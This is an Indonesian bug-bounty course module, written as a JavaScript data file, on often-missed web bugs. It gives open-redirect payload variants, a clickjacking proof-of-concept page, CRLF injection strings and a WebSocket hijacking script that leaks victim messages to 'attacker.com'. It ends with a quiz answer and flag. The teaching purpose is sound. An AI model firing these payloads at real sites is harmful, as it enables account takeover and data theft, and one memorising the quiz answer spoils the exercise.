export const missing = [
  {
    id: 'commonly-missed',
    group: 'Kerentanan Web (OWASP)',
    icon: '🧩',
    navTitle: 'Kerentanan Sering Terlewat',
    title: 'Kerentanan yang Sering Terlewat',
    subtitle: 'Kelas bug "kecil" yang banyak hunter abaikan — padahal jadi primitif chain bernilai tinggi.',
    level: 'menengah',
    blocks: [
      { type: 'p', text: 'Bug di modul ini sering dianggap sepele dan dilewati. Justru di situ nilainya: sedikit yang menguji, dan masing-masing bisa **dirangkai** menjadi serangan besar (ATO, pencurian OAuth code, XSS tersimpan di cache). Menguasai ini melengkapi fondasimu.' },

      { type: 'h', text: 'Open Redirect' },
      { type: 'p', text: 'Terjadi saat aplikasi mengarahkan pengguna ke URL yang diambil dari input tanpa validasi — biasanya parameter `?next=`, `?url=`, `?redirect=`, `?returnTo=`. Sendirian dampaknya kecil (phishing), tapi sebagai **chain** ia mematikan: mencuri `code` OAuth, melewati allowlist `redirect_uri`, atau memperkuat SSRF.' },
      { type: 'code', lang: 'text', code: `# Endpoint: /login?next=/dashboard  -> setelah login diarahkan ke "next"
# Variasi payload untuk lolos validasi naif:
/login?next=https://evil.com            # terang-terangan
/login?next=//evil.com                  # protocol-relative (sering lolos)
/login?next=/\\evil.com                  # backslash trick
/login?next=https://target.com.evil.com # suffix — domain "berisi" target.com
/login?next=https://evil.com%23@target.com
/login?next=https:evil.com              # tanpa slash

# Chain klasik: OAuth redirect_uri memvalidasi domain saja ->
# open redirect di dalam domain membocorkan "code" ke attacker = ATO.` },
      { type: 'callout', variant: 'tip', text: 'Selalu laporkan open redirect bukan sebagai bug tunggal, tapi cari apa yang bisa di-chain: alur OAuth, reset password (host injection), atau SSRF. Nilainya melonjak drastis saat digabung.' },

      { type: 'h', text: 'Clickjacking (UI Redressing)' },
      { type: 'p', text: 'Attacker memuat halaman target dalam `<iframe>` transparan di atas halaman jebakan, sehingga korban mengira mengklik tombol biasa padahal mengklik aksi sensitif di target (ganti email, hapus akun, transfer). Rentan bila halaman **tidak melarang di-frame**.' },
      { type: 'code', lang: 'html', code: `<!-- PoC: kalau ini menampilkan target di dalam frame, ia clickjackable -->
<style>iframe{opacity:0.1;position:absolute;top:-50px;width:1000px;height:800px}</style>
<button>KLIK UNTUK HADIAH</button>
<iframe src="https://target.com/account/delete"></iframe>

<!-- Uji cepat: apakah respons punya header proteksi ini? -->
# X-Frame-Options: DENY / SAMEORIGIN
# Content-Security-Policy: frame-ancestors 'none'
# Jika KEDUANYA tak ada pada halaman beraksi-sensitif -> rentan.` },
      { type: 'callout', variant: 'info', text: 'Clickjacking hanya bernilai pada halaman yang melakukan aksi state-changing berdampak dan tidak butuh langkah konfirmasi lain. Buktikan dengan PoC frame yang benar-benar bisa memicu aksi.' },

      { type: 'h', text: 'CRLF Injection & HTTP Response Splitting' },
      { type: 'p', text: 'Bila input pengguna masuk ke **header respons** (mis. `Location`, `Set-Cookie`) tanpa filter, menyisipkan `\\r\\n` (CRLF) memungkinkanmu menambah header sendiri atau bahkan memecah respons — berujung cache poisoning, session fixation, atau XSS.' },
      { type: 'code', lang: 'text', code: `# Parameter yang dipantulkan ke header Location:
/redirect?url=harmless%0d%0aSet-Cookie:%20session=attacker

# %0d%0a = CRLF. Jika lolos, server mengirim header Set-Cookie tambahan.
# Eskalasi ke response splitting (menyuntik body + XSS):
/x?p=%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0a...

# Cek: apakah karakter %0d%0a benar-benar menjadi baris header baru?` },

      { type: 'h', text: 'HTTP Parameter Pollution (HPP)' },
      { type: 'p', text: 'Mengirim parameter yang sama **dua kali** menghasilkan perilaku berbeda antar-komponen: front-end mengambil yang pertama, back-end yang terakhir (atau menggabungkannya). Bisa melewati WAF, kontrol akses, atau logika bisnis.' },
      { type: 'code', lang: 'text', code: `# Server berbeda memilih nilai berbeda dari parameter duplikat:
POST /transfer   amount=100&amount=10000
GET  /api?id=korban&id=saya      # WAF cek yang pertama, app pakai terakhir

# Tabel perilaku (hafalkan):
#   PHP/Apache      -> ambil yang TERAKHIR
#   ASP/IIS         -> GABUNG dengan koma
#   Node/Express    -> jadikan ARRAY
#   JSP/Tomcat      -> ambil yang PERTAMA
# Manfaatkan ketidaksepakatan ini untuk bypass.` },

      { type: 'h', text: 'Web Cache Deception' },
      { type: 'p', text: 'Berbeda dari cache poisoning. Di sini attacker menipu cache agar **menyimpan halaman berisi data privat korban** dengan menambahkan ekstensi statis palsu. Cache mengira `/account.php/nonexistent.css` adalah file statis lalu men-cache-nya — padahal isinya data akun korban, yang lalu bisa diakses attacker.' },
      { type: 'code', lang: 'text', code: `# Halaman privat:            https://target.com/account
# Attacker pancing korban ke: https://target.com/account/fake.css
#
# 1) Back-end abaikan "/fake.css", tetap sajikan halaman akun korban.
# 2) CDN/cache lihat ".css" -> anggap statis -> SIMPAN respons.
# 3) Attacker buka URL sama -> dapat salinan cache berisi data korban.
#
# Uji: tambah /x.css, /x.js, ?.jpg -> apakah data privat masuk cache?` },

      { type: 'h', text: 'Keamanan WebSocket' },
      { type: 'p', text: 'WebSocket (`ws://`/`wss://`) membuka kanal dua-arah persisten. Ia sering luput dari pengujian karena tidak berupa request HTTP biasa. Titik seranganya khas:' },
      { type: 'list', items: [
        '**Cross-Site WebSocket Hijacking (CSWSH)**: handshake WebSocket tidak dilindungi anti-CSRF → situs attacker membuka koneksi memakai cookie korban dan membaca/mengirim pesan atas namanya.',
        '**Tanpa otorisasi per-pesan**: server memercayai `userId` di dalam pesan WebSocket (mirip IDOR/mass assignment lewat kanal WS).',
        '**Injeksi lewat pesan**: data pesan WS mengalir ke DOM (`innerHTML`) atau ke query server → XSS/SQLi.',
        '**Origin tidak dicek** saat handshake → memperparah CSWSH.',
      ]},
      { type: 'code', lang: 'javascript', code: `// PoC CSWSH — jalankan di origin attacker; cookie korban ikut otomatis:
var ws = new WebSocket('wss://target.com/chat');
ws.onmessage = e => new Image().src = 'https://attacker.com/leak?d=' + btoa(e.data);
ws.onopen = () => ws.send('{"action":"getHistory"}');
// Jika data korban mengalir keluar -> handshake WS tak punya proteksi CSRF.` },
      { type: 'callout', variant: 'warn', text: 'Untuk semua bug di modul ini: buktikan dengan PoC ke akun/domain ujimu sendiri. CRLF, cache deception, dan CSWSH bisa mengenai pengguna nyata — uji hati-hati dan dalam scope.' },

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — DOM-based open redirection](https://portswigger.net/web-security/dom-based/open-redirection)',
        '[PortSwigger — Clickjacking](https://portswigger.net/web-security/clickjacking)',
        '[PortSwigger — WebSockets security](https://portswigger.net/web-security/websockets)',
        '[OWASP — HTTP Response Splitting / CRLF](https://owasp.org/www-community/attacks/HTTP_Response_Splitting)',
        '[PortSwigger — Web cache deception](https://portswigger.net/research/gotta-cache-em-all)',
      ]},
      { type: 'h', text: 'Latihan — HTTP Parameter Pollution' },
      { type: 'challenge', challenge: {
        kind: 'quiz',
        id: 'ch-missed-hpp',
        diff: 'menengah',
        title: 'Parameter duplikat',
        prompt: 'Kamu kirim amount=100&amount=10000 ke server PHP/Apache. Nilai mana yang dipakai, dan kenapa HPP berbahaya?',
        options: [
          'Selalu yang pertama (100), dan tidak berbahaya',
          'PHP/Apache mengambil yang TERAKHIR (10000); komponen berbeda memilih nilai berbeda, sehingga WAF/validator bisa memeriksa satu nilai sementara app memakai yang lain — bypass',
          'Keduanya langsung ditolak server',
          'Digabung jadi "100,10000" di semua server',
        ],
        answer: 1,
        flag: 'BHA{hpp_php_ambil_terakhir}',
        explain: 'HTTP Parameter Pollution: PHP=terakhir, Tomcat=pertama, Express=array, IIS=koma. Ketidaksepakatan ini melewati WAF/kontrol akses. Pertahanan: tolak/normalisasi parameter duplikat.',
      }},
    ],
  },
]
